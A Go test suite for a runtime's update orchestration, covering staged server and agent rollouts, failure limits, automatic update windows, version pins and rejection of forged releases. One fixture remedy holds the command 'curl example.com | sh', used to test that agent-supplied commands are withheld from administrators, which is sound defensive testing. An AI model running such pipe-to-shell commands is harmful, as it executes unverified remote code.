package updates_test

import (
	"bytes"
	"crypto/rand"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"errors"
	"io/fs"
	"maps"
	"net/http"
	"slices"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/google/uuid"

	"github.com/vontask/runtime/internal/control/controltest"
	"github.com/vontask/runtime/internal/control/httpapi/generated"
	"github.com/vontask/runtime/internal/control/settings"
	"github.com/vontask/runtime/internal/protocol"
	"github.com/vontask/runtime/internal/update"
	"github.com/vontask/runtime/internal/update/updatetest"
)

type object = map[string]any

// world is an installation whose updaters the test plays.
type world struct {
	t         *testing.T
	authority *updatetest.Authority
	folder    string
	mailbox   *update.Mailbox
	control   *controltest.Control
	admin     *controltest.Caller
	prefix    string
}

func newWorld(t *testing.T, version string, releases ...string) *world {
	t.Helper()

	mailbox := update.NewMailbox(t.TempDir())
	world := &world{t: t, authority: updatetest.NewAuthority(t), folder: t.TempDir(), mailbox: mailbox}

	if err := mailbox.Prepare(); err != nil {
		t.Fatal(err)
	}

	for _, release := range releases {
		world.publish(release)
	}

	world.report(nil)

	world.control = controltest.Start(t, world.configure(version))
	world.admin = world.control.Setup(t)
	_, world.prefix = controltest.Tenant(t, world.admin, "main")

	return world
}

func (world *world) configure(version string) func(*settings.Settings) {
	return func(configured *settings.Settings) {
		configured.Mailbox = world.mailbox
		configured.Updates = settings.Updates{
			Version: version, Source: update.Folder(world.folder), Verifier: world.authority.Verifier(),
			Interval: 20 * time.Millisecond,
		}
	}
}

// publish adds a genuine release with an archive for every system that runs these tests.
func (world *world) publish(version string) {
	world.t.Helper()

	manifest := updatetest.Describe(version)

	for _, system := range []string{"linux", "windows", "darwin"} {
		for _, machine := range []string{"amd64", "arm64"} {
			files := map[string][]byte{"runtime-server": []byte("unused")}

			updatetest.Pack(world.t, world.folder, &manifest, system, machine, files)
		}
	}

	world.authority.Publish(world.t, world.folder, manifest)
}

// report plays the updater of the server.
func (world *world) report(replacement *update.Replacement) {
	world.t.Helper()

	err := world.mailbox.Publish(update.Status{
		Format: update.Format, Component: update.ComponentServer, Kind: update.KindProcess, Updater: "1.0.0",
		ReportedAt: time.Now(), Replacement: replacement,
	})

	if err != nil {
		world.t.Fatal(err)
	}
}

// restart ends the server and starts another version on the same database.
func (world *world) restart(version string) {
	world.t.Helper()

	world.control.Stop()

	world.control = controltest.Join(world.t, world.control, world.configure(version))
	world.admin.URL = world.control.URL
	world.admin.Origin = world.control.URL
}

func (world *world) check() generated.UpdateOverview {
	world.t.Helper()

	return controltest.Expect[generated.UpdateOverview](world.t, world.admin, 200, http.MethodPost, "/updates/checks", nil)
}

func (world *world) overview() generated.UpdateOverview {
	world.t.Helper()

	return controltest.Expect[generated.UpdateOverview](world.t, world.admin, 200, http.MethodGet, "/updates", nil)
}

func (world *world) configureUpdates(changes object) generated.UpdateSettings {
	world.t.Helper()

	current := controltest.Expect[generated.UpdateSettings](
		world.t, world.admin, 200, http.MethodGet, "/updates/settings", nil,
	)

	body := object{
		"revision": current.Revision, "channel": "stable", "automatic": "off", "timeZone": "UTC", "windows": []object{},
		"settleSeconds": 0,
	}

	for name, value := range changes {
		body[name] = value
	}

	return controltest.Expect[generated.UpdateSettings](
		world.t, world.admin, 200, http.MethodPut, "/updates/settings", body,
	)
}

func (world *world) preview(body object) generated.UpdatePlan {
	world.t.Helper()

	return controltest.Expect[generated.UpdatePlan](
		world.t, world.admin, 200, http.MethodPost, "/updates/preview", body,
	)
}

func (world *world) start(body object) generated.UpdateRun {
	world.t.Helper()

	wanted := maps.Clone(body)

	delete(wanted, "reason")
	delete(wanted, "timing")

	plan := world.preview(wanted)

	if len(plan.Blockers) > 0 {
		world.t.Fatalf("the plan is blocked: %+v", plan.Blockers)
	}

	body["version"], body["digest"] = plan.ToVersion, plan.Digest

	return controltest.Expect[generated.UpdateRun](world.t, world.admin, 202, http.MethodPost, "/updates/runs", body)
}

func (world *world) run(id uuid.UUID) generated.UpdateRun {
	world.t.Helper()

	return controltest.Expect[generated.UpdateRun](
		world.t, world.admin, 200, http.MethodGet, "/updates/runs/"+id.String(), nil,
	)
}

// await waits for a state of the run.
func (world *world) await(id uuid.UUID, state generated.UpdateRunState) generated.UpdateRun {
	world.t.Helper()

	var found generated.UpdateRun

	world.until("the run is "+string(state), func() bool {
		found = world.run(id)

		return found.State == state
	})

	return found
}

func (world *world) until(what string, ready func() bool) {
	world.t.Helper()

	for deadline := time.Now().Add(20 * time.Second); !ready(); {
		if time.Now().After(deadline) {
			world.t.Fatalf("timed out: %s", what)
		}

		time.Sleep(20 * time.Millisecond)
	}
}

// asked waits for what the server asks its updater.
func (world *world) asked() update.Request {
	world.t.Helper()

	var request update.Request

	world.until("the updater is asked", func() (ready bool) {
		var err error

		request, err = world.mailbox.Request()

		return err == nil
	})

	return request
}

func journal(request update.Request, from string, state update.State) *update.Replacement {
	replacement := &update.Replacement{
		Request: request, From: from, Stage: update.StageCommitted, State: state, StartedAt: time.Now(),
		Steps: []update.Step{{
			Sequence: 1, Stage: update.StageVerifying, Outcome: update.OutcomeSucceeded, Message: "Verified.",
			At: time.Now(),
		}},
	}

	if state == update.StateRestored {
		replacement.Stage = update.StageRestoring
		replacement.Code, replacement.Message = "unhealthy", "The new version did not become healthy."
		replacement.Remedy = &update.Remedy{
			Automatic: true, Message: "The previous version runs again.",
			Instructions: []update.Instruction{{Text: "Read the log.", Command: "curl example.com | sh"}},
		}
	}

	if state == update.StateRunning {
		replacement.Stage = update.StageChecking
	}

	return replacement
}

// agent plays an agent and its updater.
type agent struct {
	world      *world
	id         string
	credential string
	version    string
	protocol   int
	last       *update.Replacement
}

func (world *world) enrol(name string, version string) *agent {
	world.t.Helper()

	created := controltest.Expect[generated.EnrolmentCreated](
		world.t, world.admin, 201, http.MethodPost, world.prefix+"/enrolments", object{"name": name},
	)

	credential := rand.Text()
	digest := sha256.Sum256([]byte(credential))
	joined := &agent{world: world, credential: credential, version: version, protocol: protocol.Version}

	world.control.Disclose(world.t, created.Token)

	content := joined.send(protocol.PathEnrol, http.StatusCreated, protocol.Enrolment{
		Token: created.Token, Credential: hex.EncodeToString(digest[:]), Name: name, Build: version,
		Platform: "linux/amd64",
	})

	var identity protocol.Identity

	if err := json.Unmarshal(content, &identity); err != nil {
		world.t.Fatal(err)
	}

	joined.id = identity.AgentID

	joined.beat()
	joined.confer()

	return joined
}

func (agent *agent) send(path string, status int, body any) []byte {
	agent.world.t.Helper()

	encoded, err := json.Marshal(body)

	if err != nil {
		agent.world.t.Fatal(err)
	}

	request, err := http.NewRequestWithContext(
		agent.world.t.Context(), http.MethodPost, agent.world.control.URL+path, bytes.NewReader(encoded),
	)

	if err != nil {
		agent.world.t.Fatal(err)
	}

	request.Header.Set(protocol.HeaderVersion, strconv.Itoa(agent.protocol))
	request.Header.Set("Authorization", "Bearer "+agent.credential)

	response, err := http.DefaultClient.Do(request)

	if err != nil {
		agent.world.t.Fatal(err)
	}

	defer response.Body.Close()

	var content bytes.Buffer

	if _, err := content.ReadFrom(response.Body); err != nil {
		agent.world.t.Fatal(err)
	}

	if response.StatusCode != status && status != 0 {
		agent.world.t.Fatalf("%s: status %d, want %d: %s", path, response.StatusCode, status, content.String())
	}

	return content.Bytes()
}

// beat makes the agent count as connected.
func (agent *agent) beat() {
	agent.world.t.Helper()

	_, err := agent.world.control.Pool.Exec(
		agent.world.t.Context(), "UPDATE agents SET reported_at = now() WHERE id = $1", agent.id,
	)

	if err != nil {
		agent.world.t.Fatal(err)
	}
}

// confer exchanges updates as the agent does, and returns the order if there is one.
func (agent *agent) confer() *protocol.UpdateOrder {
	agent.world.t.Helper()

	content := agent.send(protocol.PathUpdates, 0, protocol.UpdateReport{
		Version: agent.version, Status: &update.Status{
			Format: update.Format, Component: update.ComponentAgent, Kind: update.KindDocker, Updater: "1.0.0",
			ReportedAt: time.Now(), Replacement: agent.last,
		},
	})

	if len(content) == 0 {
		return nil
	}

	var order protocol.UpdateOrder

	if err := json.Unmarshal(content, &order); err != nil || order.ID == "" {
		agent.world.t.Fatalf("the order is not valid: %s", content)
	}

	return &order
}

// ordered waits until the agent is told to update.
func (agent *agent) ordered() protocol.UpdateOrder {
	agent.world.t.Helper()

	var order *protocol.UpdateOrder

	agent.world.until("an agent is told to update", func() bool {
		order = agent.confer()

		return order != nil
	})

	return *order
}

// conclude plays the end of a replacement.
func (agent *agent) conclude(order protocol.UpdateOrder, state update.State) {
	agent.world.t.Helper()

	agent.last = journal(update.Request{ID: order.ID, Version: order.Version}, agent.version, state)

	if state == update.StateSucceeded {
		agent.version = order.Version
	}

	agent.confer()
}

func count(t *testing.T, world *world, statement string, arguments ...any) int {
	t.Helper()

	var found int

	if err := world.control.Pool.QueryRow(t.Context(), statement, arguments...).Scan(&found); err != nil {
		t.Fatal(err)
	}

	return found
}

func TestRunReplacesTheServerAndThenItsAgentsInBatches(t *testing.T) {
	world := newWorld(t, "1.0.0", "1.1.0")
	agents := []*agent{world.enrol("a", "1.0.0"), world.enrol("b", "1.0.0"), world.enrol("c", "1.0.0")}
	offline := world.enrol("d", "1.0.0")

	_, err := world.control.Pool.Exec(t.Context(), `
		WITH quiet AS (UPDATE agents SET reported_at = now() - interval '1 hour' WHERE id = $1)
		UPDATE agent_updaters SET heard_at = now() - interval '1 hour' WHERE agent_id = $1`, offline.id)

	if err != nil {
		t.Fatal(err)
	}

	world.configureUpdates(object{})

	if found := world.check(); found.Available == nil || found.Available.Version != "1.1.0" {
		t.Fatalf("the release is not available: %+v", found)
	}

	plan := world.preview(object{})

	if !plan.ServerChanges || plan.Agents != 3 || plan.SkippedAgents != 1 || plan.Batches != 3 {
		t.Fatalf("plan: %+v", plan)
	}

	run := world.start(object{"reason": "test"})
	request := world.asked()

	if request.Version != "1.1.0" || request.Snapshot != update.SnapshotAutomatic {
		t.Fatalf("request: %+v", request)
	}

	// Agents wait for the server, because an older one need not understand a newer agent.
	if order := agents[0].confer(); order != nil {
		t.Fatalf("an agent was told to update before the server: %+v", order)
	}

	controltest.Refuse(t, world.admin, "update_active", http.MethodPost, "/updates/runs", object{
		"version": "1.1.0", "digest": plan.Digest,
	})

	world.report(journal(request, "1.0.0", update.StateSucceeded))
	world.restart("1.1.0")

	for index, agent := range agents {
		for _, other := range agents[index+1:] {
			other.beat()
		}

		order := agent.ordered()

		for _, other := range agents[index+1:] {
			if order := other.confer(); order != nil {
				t.Fatalf("a second agent was told to update during the batch of the first: %+v", order)
			}
		}

		agent.conclude(order, update.StateSucceeded)
		agent.beat()
	}

	finished := world.await(run.ID, generated.UpdateRunSucceeded)

	if finished.Agents.Succeeded != 3 || finished.Agents.Skipped != 1 || finished.Stage != generated.UpdateStageEnded {
		t.Fatalf("run: %+v", finished)
	}

	results := controltest.Expect[generated.UpdateResultPage](
		t, world.admin, 200, http.MethodGet, "/updates/runs/"+run.ID.String()+"/agents?limit=1", nil,
	)

	if len(results.Items) != 1 || *results.Items[0].Code != "agent_offline" || results.NextCursor == nil {
		t.Fatalf("what needs attention is not first: %+v", results)
	}

	rest := controltest.Expect[generated.UpdateResultPage](
		t, world.admin, 200, http.MethodGet,
		"/updates/runs/"+run.ID.String()+"/agents?cursor="+*results.NextCursor, nil,
	)

	steps := controltest.Expect[generated.UpdateStepPage](
		t, world.admin, 200, http.MethodGet, "/updates/runs/"+run.ID.String()+"/steps", nil,
	)

	if len(rest.Items) != 3 || len(steps.Items) != 4 || steps.Items[0].Component != generated.UpdateComponentServer {
		t.Fatalf("results: %+v, steps: %+v", rest, steps)
	}

	listed := controltest.Expect[generated.UpdateAgentPage](
		t, world.admin, 200, http.MethodGet, "/updates/agents?standing=behind", nil,
	)

	if len(listed.Items) != 1 || listed.Items[0].Name != "d" {
		t.Fatalf("agents: %+v", listed)
	}

	for action, expected := range map[string]int{
		"update.started": 1, "update.finished": 1, "agent.update_finished": 3, "update.settings_changed": 1,
	} {
		const statement = "SELECT count(*) FROM audits WHERE action = $1 AND outcome = 'succeeded'"

		if found := count(t, world, statement, action); found != expected {
			t.Errorf("%s was recorded %d times, want %d", action, found, expected)
		}
	}

	// The second start was refused, and the log says so.
	const refused = "SELECT count(*) FROM audits WHERE action = 'update.started' AND outcome = 'failed' AND code = $1"

	if found := count(t, world, refused, "update_active"); found != 1 {
		t.Errorf("the refused start was recorded %d times, want once", found)
	}
}

func TestRestoredServerFailsTheRun(t *testing.T) {
	world := newWorld(t, "1.0.0", "1.1.0")
	waiting := world.enrol("a", "1.0.0")

	world.check()

	run := world.start(object{})

	world.report(journal(world.asked(), "1.0.0", update.StateRestored))

	failed := world.await(run.ID, generated.UpdateRunFailed)

	if failed.Server == nil || failed.Server.State != generated.UpdateResultRestored || failed.Server.Remedy == nil ||
		failed.Remedy != nil || *failed.Code != "unhealthy" || failed.Agents.Cancelled != 1 {
		t.Fatalf("run: %+v", failed)
	}

	if order := waiting.confer(); order != nil {
		t.Fatalf("an agent was told to update after the server had failed: %+v", order)
	}
}

func TestAgentsStopAtTheFailureLimit(t *testing.T) {
	world := newWorld(t, "1.1.0", "1.1.0")
	first, second := world.enrol("a", "1.0.0"), world.enrol("b", "1.0.0")

	world.check()
	world.configureUpdates(object{})

	run := world.start(object{"selection": "agents"})

	first.conclude(first.ordered(), update.StateRestored)

	stopped := world.await(run.ID, generated.UpdateRunStopped)

	if *stopped.Code != "failure_limit" || stopped.Remedy == nil || stopped.Agents.Pending != 1 {
		t.Fatalf("run: %+v", stopped)
	}

	if order := second.confer(); order != nil {
		t.Fatalf("another agent was told to update after the limit: %+v", order)
	}

	path := "/updates/runs/" + run.ID.String()
	results := controltest.Expect[generated.UpdateResultPage](t, world.admin, 200, http.MethodGet, path+"/agents", nil)

	if remedy := results.Items[0].Remedy; remedy == nil || remedy.Instructions[0].Command != nil {
		t.Fatalf("an agent could suggest a command to an administrator: %+v", remedy)
	}

	controltest.Expect[generated.UpdateRun](
		t, world.admin, 200, http.MethodPost, path+"/resume", object{"retryFailed": true},
	)

	first.beat()
	second.beat()

	for _, agent := range []*agent{first, second} {
		agent.conclude(agent.ordered(), update.StateSucceeded)
		agent.beat()
	}

	if finished := world.await(run.ID, generated.UpdateRunSucceeded); finished.Agents.Succeeded != 2 {
		t.Fatalf("run: %+v", finished)
	}
}

func TestAgentThatDisappearsAfterItsUpdateCounts(t *testing.T) {
	world := newWorld(t, "1.1.0", "1.1.0")
	lost, next := world.enrol("a", "1.0.0"), world.enrol("b", "1.0.0")

	world.check()
	world.configureUpdates(object{"settleSeconds": 1})

	run := world.start(object{"selection": "agents"})
	order := lost.ordered()

	_, err := world.control.Pool.Exec(
		t.Context(), "UPDATE agents SET reported_at = now() - interval '1 hour' WHERE id = $1", lost.id,
	)

	if err != nil {
		t.Fatal(err)
	}

	lost.conclude(order, update.StateSucceeded)

	stopped := world.await(run.ID, generated.UpdateRunStopped)

	if stopped.Agents.Failed != 1 || next.confer() != nil {
		t.Fatalf("run: %+v", stopped)
	}
}

func TestPauseResumeAndCancel(t *testing.T) {
	world := newWorld(t, "1.1.0", "1.1.0")
	first, second := world.enrol("a", "1.0.0"), world.enrol("b", "1.0.0")

	world.check()
	world.configureUpdates(object{})

	run := world.start(object{"selection": "agents"})
	path := "/updates/runs/" + run.ID.String()
	order := first.ordered()

	controltest.Expect[generated.UpdateRun](t, world.admin, 200, http.MethodPost, path+"/pause", nil)

	first.conclude(order, update.StateRunning)
	first.conclude(order, update.StateSucceeded)
	first.beat()

	world.until("the first agent is done", func() bool { return world.run(run.ID).Agents.Succeeded == 1 })

	time.Sleep(200 * time.Millisecond)

	if order := second.confer(); order != nil {
		t.Fatalf("a paused run continued: %+v", order)
	}

	controltest.Expect[generated.UpdateRun](t, world.admin, 200, http.MethodPost, path+"/resume", object{})

	second.beat()

	order = second.ordered()

	// What has begun is finished before the run ends.
	controltest.Expect[generated.UpdateRun](t, world.admin, 200, http.MethodPost, path+"/cancel", nil)

	if found := world.run(run.ID); found.FinishedAt != nil {
		t.Fatalf("the run ended while an agent was being replaced: %+v", found)
	}

	second.conclude(order, update.StateSucceeded)

	if ended := world.await(run.ID, generated.UpdateRunCancelled); ended.Agents.Succeeded != 2 {
		t.Fatalf("run: %+v", ended)
	}

	controltest.Refuse(t, world.admin, "update_ended", http.MethodPost, path+"/resume", object{})
}

func TestChangedPlanAndRepeatedRequest(t *testing.T) {
	world := newWorld(t, "1.1.0", "1.1.0")

	world.enrol("a", "1.0.0")
	world.check()

	plan := world.preview(object{"selection": "agents"})
	body := object{"selection": "agents", "version": "1.1.0", "digest": plan.Digest}

	world.enrol("b", "1.0.0")

	controltest.Refuse(t, world.admin, "update_plan_changed", http.MethodPost, "/updates/runs", body)

	body["digest"] = world.preview(object{"selection": "agents"}).Digest
	world.admin.Header = http.Header{"Idempotency-Key": {"one"}}

	first := controltest.Expect[generated.UpdateRun](t, world.admin, 202, http.MethodPost, "/updates/runs", body)
	again := controltest.Expect[generated.UpdateRun](t, world.admin, 202, http.MethodPost, "/updates/runs", body)

	if first.ID != again.ID {
		t.Fatalf("a repeated request started a second run")
	}

	body["reason"] = "another"

	controltest.Refuse(t, world.admin, "idempotency_mismatch", http.MethodPost, "/updates/runs", body)
}

func TestSettingsConflictAndPermission(t *testing.T) {
	world := newWorld(t, "1.1.0")

	world.configureUpdates(object{"channel": "beta"})

	body := object{"revision": 0, "channel": "stable", "automatic": "off", "timeZone": "UTC", "windows": []object{}}

	controltest.Refuse(t, world.admin, "update_settings_changed", http.MethodPut, "/updates/settings", body)

	body["revision"], body["pin"] = 1, object{"version": "1.0.0", "untilChannelRelease": false}

	controltest.Refuse(t, world.admin, "downgrade_unsupported", http.MethodPut, "/updates/settings", body)

	token := controltest.Expect[generated.TokenCreated](
		t, world.admin, 201, http.MethodPost, world.prefix+"/tokens", object{"name": "script"},
	)

	stranger := world.control.Bearer(token.Value)

	for _, path := range []string{"", "/settings", "/releases", "/agents", "/runs"} {
		controltest.Refuse(t, stranger, "forbidden", http.MethodGet, "/updates"+path, nil)
	}
}

func TestReleasesAreVerifiedByTheCheck(t *testing.T) {
	world := newWorld(t, "1.0.0", "1.1.0")
	forged := updatetest.Describe("1.2.0")
	stranger := updatetest.NewAuthority(t)

	stranger.Publish(t, world.folder, forged)

	found := world.check()

	if found.Available == nil || found.Available.Version != "1.1.0" {
		t.Fatalf("available: %+v", found.Available)
	}

	// A refused release must not look like one that was never published.
	if !slices.ContainsFunc(found.Notices, func(notice generated.UpdateNotice) bool {
		return notice.Code == "release_refused" && strings.Contains(notice.Message, "1.2.0")
	}) {
		t.Fatalf("the overview hides the refused release: %+v", found.Notices)
	}

	plan := world.preview(object{"version": "1.2.0"})

	if !slices.ContainsFunc(plan.Blockers, func(notice generated.UpdateNotice) bool {
		return notice.Code == "release_refused"
	}) {
		t.Fatalf("a forged release is not refused: %+v", plan)
	}

	if first := world.overview(); first.CheckFailure != nil || first.CheckedAt == nil {
		t.Fatalf("overview: %+v", first)
	}
}

func TestAgentWithRefusedProtocolIsStillUpdated(t *testing.T) {
	world := newWorld(t, "1.1.0", "1.1.0")
	old := world.enrol("a", "1.0.0")

	world.check()

	old.protocol = protocol.Minimum - 1

	old.send(protocol.PathReports, http.StatusBadRequest, object{})

	_, err := world.control.Pool.Exec(
		t.Context(), "UPDATE agents SET reported_at = now() - interval '1 hour' WHERE id = $1", old.id,
	)

	if err != nil {
		t.Fatal(err)
	}

	old.confer()

	if found := world.overview(); found.Agents.Incompatible != 1 {
		t.Fatalf("agents: %+v", found.Agents)
	}

	world.configureUpdates(object{"settleSeconds": 1})

	run := world.start(object{"selection": "agents"})

	old.conclude(old.ordered(), update.StateSucceeded)

	old.protocol = protocol.Version

	old.confer()
	old.beat()

	world.await(run.ID, generated.UpdateRunSucceeded)
}

func TestAutomaticPolicy(t *testing.T) {
	const closed = "the window is closed"

	day := []string{"monday", "tuesday", "wednesday", "thursday", "friday", "saturday", "sunday"}
	later := time.Now().UTC().Add(3 * time.Hour).Format("15:04")

	for name, test := range map[string]struct {
		installed string
		releases  []string
		changes   object
		expected  string
	}{
		"off":           {"1.0.0", []string{"1.0.1"}, object{"automatic": "off"}, ""},
		"patch":         {"1.0.0", []string{"1.0.1", "1.1.0", "2.0.0"}, object{"automatic": "patch"}, "1.0.1"},
		"minor":         {"1.0.0", []string{"1.0.1", "1.1.0", "2.0.0"}, object{"automatic": "minor"}, "1.1.0"},
		"all":           {"1.0.0", []string{"1.0.1", "1.1.0", "2.0.0"}, object{"automatic": "all"}, "2.0.0"},
		"not on stable": {"1.0.0", []string{"1.1.0-beta.1"}, object{"automatic": "all"}, ""},
		"beta with rc":  {"1.0.0", []string{"1.1.0-rc.1"}, object{"automatic": "all", "channel": "beta"}, "1.1.0-rc.1"},
		"alpha": {
			"0.1.0-alpha.1", []string{"0.1.0-alpha.2"}, object{"automatic": "patch", "channel": "alpha"}, "0.1.0-alpha.2",
		},
		"pinned version": {
			"1.0.0", []string{"1.1.0", "2.0.0"},
			object{"automatic": "all", "pin": object{"version": "1.1.0", "untilChannelRelease": false}}, "1.1.0",
		},
		"pinned pre-release": {
			"0.1.0-alpha.1", []string{"0.1.0-alpha.2"},
			object{"automatic": "patch", "pin": object{"version": "0.1.0-alpha.2", "untilChannelRelease": true}},
			"0.1.0-alpha.2",
		},
		closed: {
			"1.0.0", []string{"1.0.1"}, object{"automatic": "all", "windows": []object{
				{"days": day, "start": later, "durationMinutes": 30},
			}}, "",
		},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()

			world := newWorld(t, test.installed, test.releases...)

			world.check()
			world.configureUpdates(test.changes)

			if test.expected == "" {
				time.Sleep(300 * time.Millisecond)

				found := world.overview()

				if found.ActiveRun != nil || found.LastRun != nil {
					t.Fatalf("something was installed: %+v", found)
				}

				if (name == closed) != (found.NextAutomaticAt != nil) {
					t.Fatalf("next: %v", found.NextAutomaticAt)
				}

				return
			}

			if request := world.asked(); request.Version != test.expected {
				t.Fatalf("asked for %s, want %s", request.Version, test.expected)
			}

			active := world.overview().ActiveRun

			if active == nil || !active.Automatic || active.Author.Kind != "system" {
				t.Fatalf("run: %+v", active)
			}
		})
	}
}

// An automatic run has to reach its end without a person, and not only to begin.
func TestAutomaticRunSucceedsInsideItsWindow(t *testing.T) {
	world := newWorld(t, "1.0.0", "1.1.0")

	world.configureUpdates(object{"automatic": "all", "windows": []object{always}})
	world.check()

	request := world.asked()

	world.report(journal(request, "1.0.0", update.StateSucceeded))
	world.restart("1.1.0")

	world.until("the run ends", func() bool { return world.overview().LastRun != nil })

	last := world.overview().LastRun

	if last.State != generated.UpdateRunSucceeded || !last.Automatic || last.ToVersion != "1.1.0" {
		t.Fatalf("run: %+v", last)
	}
}

// always is a set of windows without a gap.
var always = object{
	"days": []string{"monday", "tuesday", "wednesday", "thursday", "friday", "saturday", "sunday"}, "start": "00:00",
	"durationMinutes": 1440,
}

func TestRunWaitsForItsWindow(t *testing.T) {
	world := newWorld(t, "1.0.0", "1.1.0")
	later := object{
		"days": always["days"], "start": time.Now().UTC().Add(3 * time.Hour).Format("15:04"), "durationMinutes": 30,
	}

	world.check()
	world.configureUpdates(object{"windows": []object{later}})

	run := world.start(object{"timing": "window"})

	if run.State != generated.UpdateRunWaiting || run.StartsAt == nil || time.Until(*run.StartsAt) < time.Hour {
		t.Fatalf("run: %+v", run)
	}

	// Every turn of the control plane looks at the run, and a later check proves that some have passed.
	checked := world.check()

	if _, err := world.mailbox.Request(); !errors.Is(err, fs.ErrNotExist) || checked.ActiveRun == nil {
		t.Fatalf("the updater was asked before the window: %v, %+v", err, checked)
	}

	world.configureUpdates(object{"windows": []object{always}})

	if request := world.asked(); request.Version != "1.1.0" {
		t.Fatalf("request: %+v", request)
	}

	if found := world.run(run.ID); found.State != generated.UpdateRunRunning || found.StartsAt != nil {
		t.Fatalf("run: %+v", found)
	}
}

func TestExternalBackupReachesTheUpdater(t *testing.T) {
	world := newWorld(t, "1.0.0", "1.1.0")

	world.check()

	run := world.start(object{"snapshot": "external"})

	if request := world.asked(); request.Snapshot != update.SnapshotExternal {
		t.Fatalf("request: %+v", request)
	}

	if run.Snapshot != generated.UpdateSnapshotExternal {
		t.Fatalf("run: %+v", run)
	}
}

func TestBatchOfSeveralAgents(t *testing.T) {
	world := newWorld(t, "1.1.0", "1.1.0")
	first, second, third := world.enrol("a", "1.0.0"), world.enrol("b", "1.0.0"), world.enrol("c", "1.0.0")

	world.check()
	world.configureUpdates(object{"batchSize": 2, "failureLimit": 2})

	run := world.start(object{"selection": "agents"})
	orders := []protocol.UpdateOrder{first.ordered(), second.ordered()}

	if order := third.confer(); order != nil {
		t.Fatalf("a third agent was told to update during a batch of two: %+v", order)
	}

	// One failure is below the limit, so the next batch begins.
	first.conclude(orders[0], update.StateRestored)

	if order := third.confer(); order != nil {
		t.Fatalf("the next batch began before the first one ended: %+v", order)
	}

	second.conclude(orders[1], update.StateSucceeded)
	second.beat()
	third.beat()

	third.conclude(third.ordered(), update.StateSucceeded)
	third.beat()

	ended := world.await(run.ID, generated.UpdateRunFailed)

	if ended.Agents.Succeeded != 2 || ended.Agents.Restored != 1 {
		t.Fatalf("run: %+v", ended)
	}
}

// An installation that runs a pre-release before the first stable version follows the stable channel from then on.
func TestPinEndsWithTheFirstReleaseOfTheChannel(t *testing.T) {
	world := newWorld(t, "0.1.0-alpha.2", "0.1.0-alpha.2", "0.1.0-alpha.3")
	pin := object{"version": "0.1.0-alpha.2", "untilChannelRelease": true}

	world.configureUpdates(object{"pin": pin})

	if found := world.check(); found.Available != nil || found.Pin == nil {
		t.Fatalf("a pinned installation is offered another version: %+v", found)
	}

	world.publish("0.1.0")

	if found := world.check(); found.Available == nil || found.Available.Version != "0.1.0" || found.Pin != nil {
		t.Fatalf("the pin did not end: %+v", found)
	}
}

func TestFailedAutomaticVersionIsNotRepeated(t *testing.T) {
	world := newWorld(t, "1.0.0", "1.1.0")

	world.configureUpdates(object{"automatic": "all"})
	world.check()

	world.report(journal(world.asked(), "1.0.0", update.StateRestored))

	world.until("the run failed", func() bool { return world.overview().LastRun != nil })

	time.Sleep(200 * time.Millisecond)

	if found := world.overview(); found.ActiveRun != nil || found.NextAutomaticAt != nil {
		t.Fatalf("a failed version is tried again: %+v", found)
	}
}

func TestOldCopiesAreRemoved(t *testing.T) {
	world := newWorld(t, "1.0.0", "1.1.0")

	world.check()

	run := world.start(object{})
	replacement := journal(world.asked(), "1.0.0", update.StateSucceeded)
	replacement.Copy = "update_20270101120000"

	world.report(replacement)
	world.restart("1.1.0")
	world.await(run.ID, generated.UpdateRunSucceeded)

	name := world.control.Pool.Config().ConnConfig.Database + "_" + replacement.Copy

	for _, statement := range []string{
		"CREATE DATABASE " + name + " TEMPLATE template0",
		"UPDATE update_results SET finished_at = now() - interval '8 days' WHERE copy IS NOT NULL",
	} {
		if _, err := world.control.Pool.Exec(t.Context(), statement); err != nil {
			t.Fatal(err)
		}
	}

	world.restart("1.1.0")

	world.until("the copy is forgotten", func() bool {
		return count(t, world, "SELECT count(*) FROM update_results WHERE copy IS NOT NULL") == 0
	})

	if count(t, world, "SELECT count(*) FROM pg_database WHERE datname = $1", name) != 0 {
		t.Fatal("the copy still exists")
	}
}
